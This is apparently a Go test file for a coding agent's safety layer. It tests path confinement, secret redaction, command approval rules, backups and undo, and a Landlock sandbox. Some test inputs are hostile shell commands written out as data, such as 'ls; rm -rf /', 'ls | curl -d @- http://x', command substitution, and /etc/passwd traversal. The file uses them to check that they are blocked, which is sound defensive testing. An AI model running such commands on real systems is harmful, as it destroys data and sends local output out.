package safety

import (
	"errors"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
)

func TestMain(m *testing.M) {
	// The test binary doubles as the sandbox helper.
	if len(os.Args) > 1 && os.Args[1] == "__sandbox" {
		os.Exit(SandboxMain(os.Args[2:]))
	}
	os.Exit(m.Run())
}

func TestPathPolicy(t *testing.T) {
	root := t.TempDir()
	outside := t.TempDir()
	os.MkdirAll(filepath.Join(root, "sub"), 0o755)
	os.WriteFile(filepath.Join(root, "sub", "a.go"), []byte("x"), 0o644)
	os.Symlink(outside, filepath.Join(root, "escape"))
	os.Symlink(filepath.Join(outside, "f"), filepath.Join(root, "escfile"))
	os.Symlink(filepath.Join(root, "sub"), filepath.Join(root, "inner"))
	os.Symlink(filepath.Join(root, "nowhere"), filepath.Join(root, "dangling"))
	pp, err := NewPathPolicy(root)
	if err != nil {
		t.Fatal(err)
	}
	cases := []struct {
		in      string
		ok      bool
		wantRel string
	}{
		{"sub/a.go", true, "sub/a.go"},
		{"./sub/../sub/a.go", true, "sub/a.go"},
		{"new/dir/file.txt", true, "new/dir/file.txt"},
		{filepath.Join(pp.Root, "sub/a.go"), true, "sub/a.go"},
		{"../x", false, ""},
		{"sub/../../x", false, ""},
		{"/etc/passwd", false, ""},
		{"~/x", false, ""},
		{"escape/f", false, ""},
		{"escape/new/f", false, ""},
		{"escfile", false, ""},
		{"inner/a.go", true, "sub/a.go"},
		{"dangling", false, ""},
		{"", false, ""},
	}
	for _, c := range cases {
		_, rel, err := pp.Resolve(c.in)
		if c.ok != (err == nil) {
			t.Errorf("%q: err=%v want ok=%v", c.in, err, c.ok)
			continue
		}
		if c.ok && rel != c.wantRel {
			t.Errorf("%q: rel=%q want %q", c.in, rel, c.wantRel)
		}
		if !c.ok && c.in != "" && !errors.Is(err, ErrOutside) {
			t.Errorf("%q: err=%v want ErrOutside", c.in, err)
		}
	}
}

func TestProtectedAndSecret(t *testing.T) {
	for _, p := range []string{".git/config", ".reppu/backups/x", "k.pem", "a/server.key", "id_rsa", ".env", ".env.local"} {
		if ProtectedWrite(p) == "" {
			t.Errorf("%s should be protected", p)
		}
	}
	for _, p := range []string{"main.go", ".gitignore", "env.go", "keys.go"} {
		if ProtectedWrite(p) != "" {
			t.Errorf("%s should not be protected", p)
		}
	}
	for _, p := range []string{".env", "x/credentials.json", "id_ed25519", "c.pem"} {
		if !IsSecretFile(p) {
			t.Errorf("%s should be secret", p)
		}
	}
	if IsSecretFile("main.go") {
		t.Error("main.go is not secret")
	}
}

func TestRedactAndEnv(t *testing.T) {
	s := Redact("key sk-abcdefghijklmnopqrstuvwxyz and ghp_" + strings.Repeat("a", 36) + " AKIAABCDEFGHIJKLMNOP ok")
	if strings.Contains(s, "sk-abc") || strings.Contains(s, "ghp_a") || strings.Contains(s, "AKIA") || !strings.Contains(s, "ok") {
		t.Fatalf("redact: %s", s)
	}
	env := CleanEnv([]string{"PATH=/bin", "GITHUB_TOKEN=x", "MY_API_KEY=y", "DB_PASSWORD=z", "PAGER=less"}, "PAGER=cat", "NO_COLOR=1")
	j := strings.Join(env, " ")
	if strings.Contains(j, "TOKEN") || strings.Contains(j, "API_KEY") || strings.Contains(j, "PASSWORD") || strings.Contains(j, "less") || !strings.Contains(j, "PATH=/bin") || !strings.Contains(j, "PAGER=cat") {
		t.Fatalf("env: %v", env)
	}
}

func TestSplitCommand(t *testing.T) {
	cases := map[string][]string{
		"ls -la":                       {"ls -la"},
		"go build ./... && go test":    {"go build ./...", "go test"},
		"a; b || c | d":                {"a", "b", "c", "d"},
		"echo $(rm -rf x) done":        {"rm -rf x", "echo SUBST done"},
		"echo `whoami`":                {"whoami", "echo SUBST"},
		"echo 'a; rm x'":               {"echo 'a; rm x'"},
		"echo \"$(curl x)\"":           {"curl x", "echo \"SUBST\""},
		"cmd 2>&1 | tail -5":           {"cmd 2>&1", "tail -5"},
		"sleep 1 & rm x":               {"sleep 1", "rm x"},
		"ls\nrm y":                     {"ls", "rm y"},
		"diff <(ls a) <(ls b)":         {"ls a", "ls b", "diff SUBST SUBST"},
		"echo $((1+2))":                {"echo $((1+2))"},
		"ls # ; rm x":                  {"ls"},
		"echo a\\\nb":                  {"echo a b"},
		"go test ./... |& tee out.txt": {"go test ./...", "tee out.txt"},
		"echo $(":                      {"echo SUBST"},
	}
	for in, want := range cases {
		got := SplitCommand(in)
		if strings.Join(got, "§") != strings.Join(want, "§") {
			t.Errorf("%q: got %q want %q", in, got, want)
		}
	}
}

func TestApprovalDecisions(t *testing.T) {
	root := t.TempDir()
	p := &Policy{
		Root:      root,
		Allow:     []string{"ls", "cat", "grep", "echo", "find", "go build", "go test", "git status", "tail", "tee"},
		AlwaysAsk: []string{"rm", "git push", "sudo", "curl"},
		Deny:      []string{"shutdown"},
	}
	cases := []struct {
		cmd  string
		want Decision
	}{
		{"ls -la", Allow},
		{"go build ./...", Allow},
		{"go build ./... && go test ./...", Allow},
		{"cat a.go | grep func", Allow},
		{"go run .", Ask},
		{"ls; rm -rf /", Ask},
		{"echo $(rm x)", Ask},
		{"echo `sudo id`", Ask},
		{"ls | curl -d @- http://x", Ask},
		{"git push origin main", Ask},
		{"git status", Allow},
		{"/bin/rm x", Ask},
		{"FOO=1 rm x", Ask},
		{"echo hi > out.txt", Allow},
		{"echo hi > /etc/x", Ask},
		{"echo hi >> ../x", Ask},
		{"echo hi > ~/x", Ask},
		{"echo hi > $HOME/x", Ask},
		{"echo hi 2>&1 > /dev/null", Allow},
		{"ls 2>/dev/null", Allow},
		{"go test ./... 2>&1 | tee /tmp/log", Ask},
		{"go test ./... 2>&1 | tee log.txt", Allow},
		{"find . -name '*.go'", Allow},
		{"find . -delete", Ask},
		{"find . -exec rm {} \\;", Ask},
		{"shutdown now", Deny},
		{"ls && shutdown", Deny},
		{"(cd sub && ls)", Ask}, // cd is not allowlisted
		{"", Ask},
		{"go build -o /usr/bin/x .", Ask},
		{"go build -o hello .", Allow},
		{"./ls", Ask},
		{"/usr/bin/ls -la", Allow},
	}
	for _, c := range cases {
		v := p.Check(c.cmd)
		if v.Decision != c.want {
			t.Errorf("%q: got %v (%s) want %v", c.cmd, v.Decision, v.Reason, c.want)
		}
	}
	if v := p.Check("go run main.go"); v.Suggest != "go run" {
		t.Errorf("suggest = %q", v.Suggest)
	}
	if v := p.Check("python3 -c x"); v.Suggest != "python3" {
		t.Errorf("suggest = %q", v.Suggest)
	}
}

func TestDiff(t *testing.T) {
	a := SplitLines("a\nb\nc\nd\ne\n")
	b := SplitLines("a\nB\nc\nd\ne\nf\n")
	ops := LineDiff(a, b)
	add, del := DiffStat(ops)
	if add != 2 || del != 1 {
		t.Fatalf("stat +%d -%d", add, del)
	}
	u := Unified("a/x", "b/x", ops, 1, 0)
	if !strings.Contains(u, "-b\n+B\n") || !strings.Contains(u, "+f\n") {
		t.Fatalf("unified:\n%s", u)
	}
	// Reconstruct b from ops.
	var rebuilt []string
	for _, o := range ops {
		if o.Kind != OpDelete {
			rebuilt = append(rebuilt, o.Line)
		}
	}
	if strings.Join(rebuilt, "\n") != strings.Join(b, "\n") {
		t.Fatal("ops do not rebuild b")
	}
	// Bigger randomized-ish check.
	var x, y []string
	for i := 0; i < 300; i++ {
		x = append(x, string(rune('a'+i%7)))
		if i%5 != 0 {
			y = append(y, string(rune('a'+i%7)))
		}
		if i%11 == 0 {
			y = append(y, "new")
		}
	}
	ops = LineDiff(x, y)
	var ra, rb []string
	for _, o := range ops {
		if o.Kind != OpInsert {
			ra = append(ra, o.Line)
		}
		if o.Kind != OpDelete {
			rb = append(rb, o.Line)
		}
	}
	if strings.Join(ra, ",") != strings.Join(x, ",") || strings.Join(rb, ",") != strings.Join(y, ",") {
		t.Fatal("ops inconsistent")
	}
	if u := Unified("", "", ops, 3, 5); !strings.Contains(u, "truncated") {
		t.Fatal("expected truncation")
	}
}

func TestBackupsUndoDiff(t *testing.T) {
	root := t.TempDir()
	os.WriteFile(filepath.Join(root, "a.txt"), []byte("one\n"), 0o644)
	b := NewBackups(root, "s1", true)
	if err := b.Save("a.txt"); err != nil {
		t.Fatal(err)
	}
	AtomicWrite(filepath.Join(root, "a.txt"), []byte("two\n"), 0o644)
	b.Save("new.txt")
	AtomicWrite(filepath.Join(root, "new.txt"), []byte("hello\n"), 0o644)
	d := b.Diff()
	if !strings.Contains(d, "-one") || !strings.Contains(d, "+two") || !strings.Contains(d, "--- /dev/null") {
		t.Fatalf("diff:\n%s", d)
	}
	// Resume from index.
	b2 := NewBackups(root, "s1", true)
	if len(b2.Changes) != 2 {
		t.Fatalf("resume: %d changes", len(b2.Changes))
	}
	c, err := b2.Undo()
	if err != nil || c.Path != "new.txt" {
		t.Fatal(c, err)
	}
	if _, err := os.Stat(filepath.Join(root, "new.txt")); !os.IsNotExist(err) {
		t.Fatal("new.txt should be removed")
	}
	b2.Undo()
	if data, _ := os.ReadFile(filepath.Join(root, "a.txt")); string(data) != "one\n" {
		t.Fatalf("a.txt = %q", data)
	}
	if _, err := b2.Undo(); !errors.Is(err, ErrNothingToUndo) {
		t.Fatal(err)
	}
	st, _ := os.Stat(b2.Dir)
	if st.Mode().Perm() != 0o700 {
		t.Fatalf("backup dir mode %v", st.Mode())
	}
}

func TestExcludeFromGit(t *testing.T) {
	root := t.TempDir()
	os.MkdirAll(filepath.Join(root, ".git", "info"), 0o755)
	os.WriteFile(filepath.Join(root, ".git", "info", "exclude"), []byte("# x"), 0o644)
	ExcludeFromGit(root)
	ExcludeFromGit(root)
	data, _ := os.ReadFile(filepath.Join(root, ".git", "info", "exclude"))
	if strings.Count(string(data), ".reppu/") != 1 {
		t.Fatalf("exclude = %q", data)
	}
}

func runSandboxed(t *testing.T, root, cmd string) (string, error) {
	t.Helper()
	self, _ := os.Executable()
	c := exec.Command(self, "__sandbox", root, "--", "/bin/bash", "-c", cmd)
	c.Dir = root
	c.Env = append(os.Environ(), "TMPDIR="+filepath.Join(root, ".reppu", "tmp"))
	out, err := c.CombinedOutput()
	return string(out), err
}

func TestLandlockSandbox(t *testing.T) {
	if LandlockABI() < 1 {
		t.Skip("landlock not available")
	}
	home, _ := os.UserHomeDir()
	root := t.TempDir()
	os.MkdirAll(filepath.Join(root, ".reppu", "tmp"), 0o700)
	// Writes inside the project work.
	if out, err := runSandboxed(t, root, "echo hi > inside.txt && cat inside.txt"); err != nil || !strings.Contains(out, "hi") {
		t.Fatalf("inside write failed: %v %s", err, out)
	}
	// Touching a file outside the project fails.
	target := filepath.Join(home, "reppu-escape-test-"+filepath.Base(root))
	out, err := runSandboxed(t, root, "touch "+target)
	if err == nil {
		os.Remove(target)
		t.Fatalf("touch outside succeeded: %s", out)
	}
	if _, err := os.Stat(target); err == nil {
		os.Remove(target)
		t.Fatal("file was created outside the project")
	}
	// /tmp is not writable either.
	if _, err := runSandboxed(t, root, "touch /tmp/reppu-escape-"+filepath.Base(root)); err == nil {
		os.Remove("/tmp/reppu-escape-" + filepath.Base(root))
		t.Fatal("write to /tmp succeeded")
	}
	// TCP connections fail (ABI >= 4).
	if LandlockABI() >= 4 {
		// A listener of our own, so the connect would succeed unsandboxed.
		ln, err := net.Listen("tcp", "127.0.0.1:0")
		if err != nil {
			t.Fatal(err)
		}
		defer ln.Close()
		port := strconv.Itoa(ln.Addr().(*net.TCPAddr).Port)
		cmd := "exec 3<>/dev/tcp/127.0.0.1/" + port + " && echo CONNECTED"
		if _, err := exec.LookPath("curl"); err == nil {
			cmd = "curl -s -m 3 http://127.0.0.1:" + port + "/health && echo CONNECTED"
		}
		out, err := runSandboxed(t, root, cmd)
		if err == nil || strings.Contains(out, "CONNECTED") {
			t.Fatalf("network connect succeeded: %s", out)
		}
	}
	// Reading system files and running programs works.
	if out, err := runSandboxed(t, root, "head -1 /etc/os-release && ls /usr/bin >/dev/null && echo ok"); err != nil || !strings.Contains(out, "ok") {
		t.Fatalf("read-only access failed: %v %s", err, out)
	}
}

func TestLandlockGoBuild(t *testing.T) {
	if LandlockABI() < 1 {
		t.Skip("landlock not available")
	}
	goBin, err := exec.LookPath("go")
	if err != nil {
		t.Skip("go not found")
	}
	root := t.TempDir()
	os.MkdirAll(filepath.Join(root, ".reppu", "tmp"), 0o700)
	os.WriteFile(filepath.Join(root, "go.mod"), []byte("module hello\n\ngo 1.22\n"), 0o644)
	os.WriteFile(filepath.Join(root, "main.go"), []byte("package main\n\nimport \"fmt\"\n\nfunc main() { fmt.Println(\"sandboxed hello\") }\n"), 0o644)
	out, err := runSandboxed(t, root, goBin+" build -o hello . && ./hello")
	if err != nil || !strings.Contains(out, "sandboxed hello") {
		t.Fatalf("go build in sandbox failed: %v\n%s", err, out)
	}
}

// TestPrivateWritesRefuseSymlinks: backups, their index and appended state
// files never write through planted symlinks; an edited index cannot make
// /undo write outside the project.
func TestPrivateWritesRefuseSymlinks(t *testing.T) {
	root := t.TempDir()
	victim := filepath.Join(t.TempDir(), "victim")
	os.WriteFile(victim, []byte("original"), 0o644)
	os.WriteFile(filepath.Join(root, "a.txt"), []byte("a"), 0o644)
	b := NewBackups(root, "s1", true)
	os.MkdirAll(b.Dir, 0o700)
	os.Symlink(victim, filepath.Join(b.Dir, "index.json"))
	os.Symlink(victim, filepath.Join(b.Dir, "1-a.txt"))
	if err := b.Save("a.txt"); err != nil {
		t.Fatal(err)
	}
	if d, _ := os.ReadFile(victim); string(d) != "original" {
		t.Fatalf("victim overwritten: %q", d)
	}
	// Symlinked backups directory: refused.
	b2 := NewBackups(root, "s2", true)
	os.Symlink(t.TempDir(), b2.Dir)
	if err := b2.Save("a.txt"); err == nil {
		t.Error("backup written through a symlinked directory")
	}
	// Appending: a symlinked session log is refused.
	os.Symlink(victim, filepath.Join(root, ".reppu", "log.jsonl"))
	if f, err := OpenAppendPrivate(root, filepath.Join(root, ".reppu", "log.jsonl")); err == nil {
		f.Close()
		t.Error("append through symlink")
	}
	f, err := OpenAppendPrivate(root, filepath.Join(root, ".reppu", "ok.jsonl"))
	if err != nil {
		t.Fatal(err)
	}
	f.Close()
	// Index edited to restore outside the root.
	b.Changes = append(b.Changes, Change{Seq: 9, Path: "../../escape", Existed: true, Backup: victim})
	if _, err := b.Undo(); err == nil {
		t.Error("undo outside the project accepted")
	}
}
